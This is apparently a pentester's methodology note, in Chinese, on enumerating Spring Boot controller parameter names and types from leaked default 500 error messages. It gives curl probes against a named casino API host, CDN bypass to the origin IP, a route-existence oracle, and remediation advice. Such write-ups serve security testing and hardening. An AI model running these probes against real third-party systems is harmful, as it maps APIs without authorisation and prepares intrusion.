# Spring Boot 原生 500 缺参回显 → 枚举 Controller 参数签名

## 0. 适用面与前置
- 后端是 Spring Boot（或任何把 `MethodArgumentTypeMismatchException` / `MissingServletRequestParameterException` 交给默认 `BasicErrorController` 渲染的 Spring MVC 应用）。
- 该路径**没有**被全局 ExceptionHandler / 网关统一改写错误体；能区分“后端原生错误 JSON”和“网关信封”。
- 零凭据：不需要 Cookie / Authorization / token / 签名头，带浏览器 UA 即可。
- 执行机有系统代理时必须 `--noproxy '*'`；目标前置 CDN 且会拦时，用 `--resolve HOST:443:<源站IP>` 直连源站，并保持 SNI/Host 一致。

> 关键概念：**原生错误页 vs 网关信封**。
> 原生 Spring 错误是 `{"timestamp":...,"status":500,"error":"Internal Server Error","message":"...","path":"/api/xxx"}`；
> 网关信封是业务壳 `{"result":500,"info":"The system is busy, please try again later.","data":null,"arrs":null,"success":false}`（固定长度，本例 107B）。
> 只有原生 500 里才带参数名；信封 404 说明该路径根本没进后端。

## 1. 选一个真实路由（从 JS bundle / APK DEX / 报错栈 / 文档里拿路径前缀）
本例前缀 `/api/msg/`，已知业务路由 `/api/msg/email/messageByType`。

## 2. 首次探针：不带任何 query，直接打
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=casino-api.bangbet.com

curl -sk --noproxy '*' -A "$UA" -D - \
  "https://$H/api/msg/email/messageByType"
```
命中回显（HTTP 500，约 338~344B）：
```json
{"timestamp":"2026-11-12T16:25:54.966+0000","status":500,"error":"Internal Server Error",
 "message":"Optional int parameter 'type' is present but cannot be translated into a null value due to being declared as a primitive type. ...",
 "path":"/api/msg/email/messageByType"}
```
判据：`message` 里出现 `Optional int parameter '<name>' is present but cannot be translated ...`（或 `Required request parameter '<name>' for method parameter type ... is not present`）。这就是该 handler 的**第一个必填参数名**，并且 `int` 说明是 primitive（不能为 null，传空串也会炸）。

## 3. 逐级补齐，把下一个参数名顶出来
```bash
curl -sk --noproxy '*' -A "$UA" \
  "https://$H/api/msg/email/messageByType?type=1"
```
`message` 切换为 `... 'pageNum' ...`，再补：
```bash
curl -sk --noproxy '*' -A "$UA" \
  "https://$H/api/msg/email/messageByType?type=1&pageNum=1"
# → 'sizeNum'
```
每补一个合法值，Spring 就报下一个缺失/不匹配的参数，直到参数集齐全进入 handler。这样可把 Controller 方法签名的**参数名 + Java 类型 + 是否 primitive** 完整枚举出来（本例 type / pageNum / sizeNum 全为 primitive int）。

类型探针（可选，拿更精确的类型）：
```bash
# 传非数字 → HttpMessageNotReadable/TypeMismatch 原文会给出目标类型
curl -sk --noproxy '*' -A "$UA" "https://$H/api/msg/email/readAll?type=abc"
# HTTP 400 277B: "Failed to convert value of type 'java.lang.String' to required type 'int'"
```

## 4. 阴性对照（必做，否则结论不成立）
```bash
curl -sk --noproxy '*' -A "$UA" "https://$H/api/msg/nonexistent_zzx"
```
期望：HTTP 404 + 网关信封（本例 107B）
```json
{"result":500,"info":"The system is busy, please try again later.","data":null,"arrs":null,"success":false}
```
- 不存在 → 网关信封 404；
- 存在但缺参 → 原生 Spring 500。
两者字节体积、JSON 结构都不同，这就是**路由存在性 oracle**：不用爆破，直接问后端“这个 handler 在不在”。

## 5. 补齐参数看门禁在哪一层（确定影响面）
```bash
curl -sk --noproxy '*' -A "$UA" \
  "https://$H/api/msg/email/messageByType?type=1&pageNum=1&sizeNum=10"
# HTTP 200 75B {"result":0,"info":"403 Forbidden","data":null,"arrs":null,"success":false}
```
判据：参数齐全后返回的是**业务信封**（200 + result/info），说明请求已经进 Controller，被 handler 内的鉴权逻辑挡住。此路线的价值到此为止 —— 拿到的是实现细节，不是消息内容。
反例（要警惕）：若补齐后直接返回数据，则升级为未授权访问，按 unauthorized 单独记录。

## 6. 多入口一致性（证明是部署侧问题而非单点）
同一组请求在多个入口打，回显字节级一致即可把后端归属钉死为同一个 Spring Boot 应用：
- 主 API 子域 `casino-api.<brand>.com`
- 姊妹子域 `casino-apic.<brand>.com`
- AWS Global Accelerator 边缘 IP（`--resolve` 或 `Host:` 头复用 vhost）
- 源站 ELB IP

## 7. 指纹顺带收获
- `springfox 2.9.2` 静态面（`/swagger-ui.html`、`/webjars/...`、knife4j 外壳）可读但 `/v2/api-docs`、`/v3/api-docs` 被网关 404 封装 → 原生错误回显就成了**唯一可用的接口契约来源**，顺着它继续补参数即可还原接口签名。

## 8. 失败/误判的常见原因
| 现象 | 原因 |
|---|---|
| 任何路径都返回同一种 500 | 网关/反向代理自己的错误页，不是后端；换路径长度、看有无 `path` 字段 |
| 缺参返回 4xx 业务信封 | 全局 `@ControllerAdvice` 把异常包装了，此手法失效 |
| 报 `Required request parameter ... is not present` | 说明参数是 String 且非必填/必填判断不同，同样能拿名字，继续补 |
| 补参后一直 500 但名字不变 | 类型不对（如要 long/Date/枚举），换值形态再试 |
| 走代理返回异常体积 | 必须 `--noproxy '*'`；CDN 拦则 `--resolve` 源站并保持 Host |

## 9. 修复建议（供防守方）
- 生产环境 `server.error.include-message=never`，并注册 `@ControllerAdvice` 统一异常响应；
- 网关对后端 5xx 一律改写为统一信封，禁止回传 `timestamp/message/path`；
- 对参数校验失败返回固定文案，不回显参数名与目标类型。